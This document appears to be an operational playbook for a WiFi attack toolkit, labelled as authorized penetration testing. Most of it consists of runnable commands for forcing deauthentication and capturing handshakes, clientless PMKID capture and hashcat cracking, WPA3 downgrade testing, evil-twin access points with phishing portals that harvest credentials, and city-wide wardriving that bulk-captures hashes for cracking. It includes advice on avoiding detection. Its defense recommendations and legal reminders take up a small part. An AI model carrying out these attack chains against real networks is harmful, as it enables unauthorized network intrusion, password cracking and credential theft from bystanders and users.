# WiFi Security Testing Attack Workflows 2025-2026

**AUTHORIZED PENETRATION TESTING ONLY**

This document outlines complete attack chains for WiFi security testing in modern environments.

---

## Table of Contents

1. [WPA2-PSK Assessment](#wpa2-psk-assessment)
2. [PMKID Clientless Attack](#pmkid-clientless-attack)
3. [WPA3 Security Testing](#wpa3-security-testing)
4. [Evil Twin + Credential Harvesting](#evil-twin--credential-harvesting)
5. [Mass Wardriving Operations](#mass-wardriving-operations)
6. [Attack Chain Combinations](#attack-chain-combinations)

---

## WPA2-PSK Assessment

### Traditional 4-Way Handshake Capture

**Target:** WPA2-PSK networks with active clients

**Attack Flow:**
```
1. Reconnaissance
   ↓
2. Monitor Mode
   ↓
3. Target Selection
   ↓
4. Deauthentication (force handshake)
   ↓
5. Handshake Capture
   ↓
6. Offline Cracking
```

**Implementation:**
```bash
# Step 1: Enable monitor mode
python tools/aircrack_wrapper.py --interface wlan0 --enable-monitor

# Step 2: Scan for networks
python tools/aircrack_wrapper.py --interface wlan0mon --scan --duration 60

# Step 3: Capture handshake
python tools/aircrack_wrapper.py \
    --interface wlan0mon \
    --target-bssid AA:BB:CC:DD:EE:FF \
    --channel 6 \
    --capture-handshake \
    --deauth

# Step 4: Crack with hashcat
# Convert to hashcat format first (aircrack-ng creates .cap files)
# Then use hashcat mode 22000
hashcat -m 22000 -a 0 capture-01.22000 rockyou.txt -w 4 -O
```

**Success Indicators:**
- ✓ WPA handshake captured (verify with airodump-ng)
- ✓ Hash converted to hashcat format
- ✓ Hashcat successfully processes file

**Time Estimate:** 5-30 minutes (capture) + variable (cracking)

---

## PMKID Clientless Attack

### CVE-2018-14526 Exploitation

**Target:** WPA2-PSK networks (no clients required!)

**Attack Flow:**
```
1. Reconnaissance
   ↓
2. PMKID Capture (passive or active)
   ↓
3. Hash Conversion
   ↓
4. Offline Cracking
```

**Advantages over Traditional:**
- ✅ No clients required
- ✅ No deauthentication needed
- ✅ Faster capture
- ✅ Less detectable

**Implementation:**
```bash
# Option A: Using hcxdumptool directly
sudo hcxdumptool -i wlan0mon -o pmkid_capture.pcapng --enable_status=15

# Convert to hashcat
hcxpcapngtool -o pmkid.22000 pmkid_capture.pcapng

# Crack with hashcat
hashcat -m 22000 pmkid.22000 rockyou.txt -w 4 -O

# Option B: Using automated tool
python tools/pmkid_attack.py \
    --interface wlan0 \
    --target-bssid AA:BB:CC:DD:EE:FF \
    --wordlist rockyou.txt \
    --duration 300
```

**Success Indicators:**
- ✓ PMKID captured (check hcxpcapngtool output)
- ✓ Hash format verified (mode 22000)
- ✓ Non-zero hashcat keyspace

**Vulnerability Check:**
```bash
# Not all routers are vulnerable
# Test by attempting PMKID capture
python tools/pmkid_attack.py --interface wlan0 --scan --test-pmkid
```

**Time Estimate:** 30 seconds - 5 minutes (capture) + variable (cracking)

**Mitigation:**
- Disable 802.11r Fast Transition
- Update router firmware
- Use WPA3-only mode

---

## WPA3 Security Testing

### Dragonblood & Transition Mode Attacks

**Target:** WPA3-SAE and WPA2/WPA3 transition networks

**Attack Vectors:**

#### 1. Dragonblood Suite (CVE-2019-13377, CVE-2019-13456)
```bash
# Scan for WPA3 networks
python tools/wpa3_attacks.py --interface wlan0 --scan

# Test for Dragonblood vulnerabilities
python tools/wpa3_attacks.py \
    --interface wlan0 \
    --target-bssid AA:BB:CC:DD:EE:FF \
    --test-dragonblood
```

**Dragonblood Attacks:**
- **Downgrade Attack:** Force WPA3 → WPA2 transition
- **Side-Channel:** Timing attacks on SAE handshake
- **Denial of Service:** Resource exhaustion

#### 2. Transition Mode Exploitation
```bash
# Check if network supports both WPA2 and WPA3
python tools/wpa3_attacks.py \
    --interface wlan0 \
    --target-bssid AA:BB:CC:DD:EE:FF \
    --test-wpa3-downgrade

# If vulnerable, force WPA2 and capture PMKID
python tools/pmkid_attack.py --interface wlan0 --target-bssid <BSSID>
```

#### 3. SAE Timing Attacks
```bash
# Detect SAE timing vulnerabilities
python tools/wpa3_attacks.py \
    --interface wlan0 \
    --target-bssid AA:BB:CC:DD:EE:FF \
    --test-sae-timing
```

**Important Notes:**
- ⚠️ Pure WPA3-SAE handshakes **cannot be cracked offline** (forward secrecy)
- ✓ Transition mode networks may fall back to WPA2 (exploitable)
- ✓ Dragonblood vulnerabilities may allow side-channel attacks

**Success Indicators:**
- ✓ Transition mode detected
- ✓ Downgrade to WPA2 successful
- ✓ PMKID captured from WPA2 fallback
- ✓ SAE timing variance detected

**Time Estimate:** 2-10 minutes (testing)

**References:**
- Dragonblood: https://wpa3.mathyvanhoef.com/
- CVE-2019-13377, CVE-2019-13456

---

## Evil Twin + Credential Harvesting

### Social Engineering Attack Chain

**Target:** Users on any network (exploits human behavior, not crypto)

**Attack Flow:**
```
1. Target Selection
   ↓
2. Deauthentication (disconnect users)
   ↓
3. Evil Twin AP (fake network)
   ↓
4. Captive Portal (credential harvest)
   ↓
5. Credential Capture
```

**Implementation:**
```bash
# Deploy evil twin
python tools/evil_twin_portal.py \
    --interface wlan0 \
    --ssid "Starbucks WiFi" \
    --channel 6 \
    --template generic

# With WPA2 security
python tools/evil_twin_portal.py \
    --interface wlan0 \
    --ssid "Corporate_WiFi" \
    --channel 11 \
    --security wpa2 \
    --password "Welcome123"

# View captured credentials
cat evil_twin_logs/captured_credentials.log
```

**Components:**
1. **hostapd:** Rogue access point
2. **dnsmasq:** DHCP/DNS with wildcard DNS poisoning
3. **iptables:** HTTP/HTTPS redirection
4. **Captive Portal:** HTML credential harvester
5. **Logger:** Python HTTP server storing credentials

**Phishing Templates:**
- Generic WiFi login
- Hotel WiFi portal
- Coffee shop authentication
- Corporate network login
- Social media login pages

**Detection Risk:**
- Medium to High (visible as duplicate SSID)
- Mitigate: Use different channel
- Mitigate: Deploy physically close to victims

**Legal Compliance:**
- ⚠️ **EXTREMELY HIGH LEGAL RISK**
- ✅ Only use on networks you own
- ✅ Require signed authorization
- ✅ No credential storage beyond testing

**Success Indicators:**
- ✓ Clients connect to evil twin
- ✓ Captive portal displayed
- ✓ Credentials captured
- ✓ Session maintained without suspicion

**Time Estimate:** 5-15 minutes (setup) + variable (user interaction)

**Countermeasures:**
- WPA3 (802.11w PMF)
- Certificate pinning
- User education
- WIDS/WIPS detection

---

## Mass Wardriving Operations

### GPS-Enabled Bulk Network Discovery

**Target:** Large geographic areas, multiple networks

**Attack Flow:**
```
1. Equipment Setup (GPS + WiFi)
   ↓
2. Route Planning
   ↓
3. Continuous Scanning
   ↓
4. Bulk Capture (PMKID + Handshakes)
   ↓
5. Database + Mapping
   ↓
6. Offline Analysis
```

**Implementation:**
```bash
# Full wardriving session
python tools/wardriving_system.py \
    --interface wlan0 \
    --mode full \
    --duration 3600 \
    --gps-device /dev/ttyUSB0

# View results
ls wardriving_20250115_140530/
# Output:
#   mass_capture.pcapng
#   mass_capture.22000        # Hashcat format
#   wardrive_map.kml          # Google Earth
#   wardrive_report.txt
```

**Wardriving Modes:**

1. **Kismet Mode:** Best for mapping
```bash
python tools/wardriving_system.py --interface wlan0 --mode kismet
# Output: Detailed network database with GPS
```

2. **Capture Mode:** Best for PMKID collection
```bash
python tools/wardriving_system.py --interface wlan0 --mode capture --duration 1800
# Output: Mass handshake/PMKID captures
```

3. **Full Mode:** Combined mapping + capture
```bash
python tools/wardriving_system.py --interface wlan0 --mode full
# Output: Both database and captures
```

**Portable Rig Design (2025-2026):**
```
Hardware:
- Raspberry Pi 4 (8GB) or laptop
- External WiFi adapter (Alfa AWUS036ACH recommended)
- USB GPS receiver (GlobalSat BU-353S4)
- Power bank (20,000+ mAh)
- Directional antenna (optional, for range)

Software Stack:
- Kali Linux ARM / x86
- hcxdumptool (capture)
- Kismet (mapping)
- gpsd (GPS daemon)
- This toolkit (automation)

Cost: ~$200-400
```

**Data Processing:**
```bash
# After wardriving, process all captures
cd wardriving_20250115_140530/

# Convert all captures to hashcat
hcxpcapngtool -o all_hashes.22000 mass_capture.pcapng

# View statistics
hashcat --keyspace all_hashes.22000

# Start cracking operation
hashcat -m 22000 all_hashes.22000 rockyou.txt -w 4 -O
```

**Visualization:**
```bash
# Open KML in Google Earth
google-earth wardrive_map.kml

# Or import to Wigle.net (public wardriving database)
# https://wigle.net/
```

**Legal Considerations:**
- ✅ Passive scanning (no AP connection) is generally legal in most jurisdictions
- ⚠️ Capturing handshakes may be gray area
- ❌ Cracking passwords without authorization is illegal
- ✅ Use for site surveys of YOUR OWN networks

**Success Indicators:**
- ✓ GPS fix acquired (lat/lon accurate)
- ✓ Continuous network detection
- ✓ PMKIDs/handshakes captured
- ✓ Geographic data logged

**Time Estimate:** Variable (1-8 hours typical wardrive)

**Statistics:**
- Average urban area: 50-200 networks per hour
- PMKID success rate: ~30-50% of WPA2 networks
- Data volume: ~100MB per hour

---

## Attack Chain Combinations

### Multi-Vector Approaches

#### Scenario 1: Corporate Penetration Test

**Goal:** Assess corporate WiFi security

```bash
# Phase 1: Reconnaissance
python tools/wifi_scanner.py --interface wlan0 --duration 300

# Phase 2: PMKID (passive)
python tools/pmkid_attack.py --interface wlan0 --scan --capture-all

# Phase 3: Active handshake capture (if PMKID fails)
python tools/aircrack_wrapper.py --interface wlan0mon \
    --target-bssid <CORP_BSSID> \
    --capture-handshake --deauth

# Phase 4: Offline cracking
# - Start with common corporate passwords
# - Progress to rule-based attacks
# - Use GPU cluster if available

# Phase 5: If crypto fails, try evil twin
python tools/evil_twin_portal.py --interface wlan0 \
    --ssid "CorpWiFi-Guest" \
    --template corporate
```

#### Scenario 2: ISP Router Assessment

**Goal:** Test default ISP router credentials

```bash
# ISP routers often use:
# - 10-character alphanumeric passwords
# - Serial number-based passwords
# - Default WPS PINs

# PMKID capture
python tools/pmkid_attack.py --interface wlan0 --target-bssid <ISP_BSSID>

# Crack with ISP-specific masks
hashcat -m 22000 -a 3 pmkid.22000 ?u?u?u?u?d?d?d?d -w 4 -O
hashcat -m 22000 -a 3 pmkid.22000 ?1?1?1?1?1?1?1?1?1?1 -1 ?l?u?d -w 4 -O
```

#### Scenario 3: Red Team Exercise

**Goal:** Gain network access by any means

```bash
# Multi-pronged attack

# Vector 1: PMKID (silent)
python tools/pmkid_attack.py --interface wlan0 --capture-all &

# Vector 2: Evil twin (social engineering)
python tools/evil_twin_portal.py --interface wlan1 --ssid "Free_Guest_WiFi" &

# Vector 3: WPA3 testing
python tools/wpa3_attacks.py --interface wlan0 --scan --test-all

# Monitor all attacks
tail -f pmkid_attack.log evil_twin.log wpa3_test.log
```

#### Scenario 4: Site Survey + Security Audit

**Goal:** Map all networks and assess security posture

```bash
# Wardriving for comprehensive mapping
python tools/wardriving_system.py --interface wlan0 --mode full --duration 3600

# Analyze results for:
# - Open networks
# - WEP networks (legacy, insecure)
# - WPA2 PMKID-vulnerable
# - WPA3 transition mode
# - Weak encryption

# Generate security report
python main.py --report --input wardriving_*/wardrive_report.txt
```

---

## Defense Recommendations

Based on these attack vectors, recommend to clients:

1. **WPA3-Only Mode**
   - Disable WPA2/WPA3 transition
   - Enable 802.11w (Management Frame Protection)

2. **Strong Passphrases**
   - Minimum 20 characters
   - Not in dictionaries
   - Random generation recommended

3. **Disable Unnecessary Features**
   - Disable WPS
   - Disable 802.11r (if PMKID is concern)

4. **Network Segmentation**
   - Separate guest networks
   - VLAN isolation
   - Firewall between WiFi and LAN

5. **Monitoring**
   - Deploy WIDS/WIPS
   - Alert on deauth attacks
   - Detect rogue APs
   - Monitor for evil twins

6. **Updates**
   - Keep firmware current
   - Patch Dragonblood vulnerabilities
   - Replace legacy hardware

7. **User Education**
   - Beware of unexpected login pages
   - Verify certificate warnings
   - Use VPN on public WiFi

---

## Deliverables for Engagement

After testing, provide client with:

1. **Executive Summary**
   - Risk overview
   - Critical findings
   - Prioritized recommendations

2. **Technical Report**
   - Methodology used
   - Attack chains attempted
   - Specific vulnerabilities found
   - Evidence (screenshots, logs)

3. **Remediation Guide**
   - Step-by-step fixes
   - Configuration recommendations
   - Timeline for patches

4. **Evidence Package**
   - Captured handshakes (encrypted)
   - Network maps
   - Tool outputs
   - Vulnerability scans

---

## Tool Selection Matrix

| Scenario | Best Tool | Alternative |
|----------|-----------|-------------|
| WPA2 with clients | `aircrack_wrapper.py` | Manual aircrack-ng |
| WPA2 no clients | `pmkid_attack.py` | hcxdumptool + hashcat |
| WPA3 testing | `wpa3_attacks.py` | Manual Dragonblood tests |
| Social engineering | `evil_twin_portal.py` | Manual hostapd setup |
| Large area mapping | `wardriving_system.py` | Kismet alone |
| Password cracking | Hashcat (see docs/) | John the Ripper |
| Automation | `bettercap_automation.py` | Manual bettercap |

---

## Emergency Stop

If something goes wrong during testing:

```bash
# Kill all WiFi attacks
sudo pkill -f "aircrack"
sudo pkill -f "hcxdumptool"
sudo pkill -f "hostapd"
sudo pkill -f "dnsmasq"

# Restore network interfaces
sudo airmon-ng stop wlan0mon
sudo systemctl restart NetworkManager

# Clear iptables rules
sudo iptables -F
sudo iptables -t nat -F
```

---

## References & Further Reading

- **Aircrack-ng:** https://aircrack-ng.org/
- **Hashcat:** https://hashcat.net/
- **hcxtools:** https://github.com/ZerBea/hcxtools
- **Dragonblood:** https://wpa3.mathyvanhoef.com/
- **PMKID Attack:** https://hashcat.net/forum/thread-7717.html
- **Bettercap:** https://bettercap.org/
- **Kismet:** https://kismetwireless.net/

---

## Legal Compliance Reminder

Every tool and technique in this document requires:
- ✅ **Written authorization**
- ✅ **Defined scope**
- ✅ **Legal compliance**
- ✅ **Responsible disclosure**

Unauthorized use is **illegal** and **unethical**.
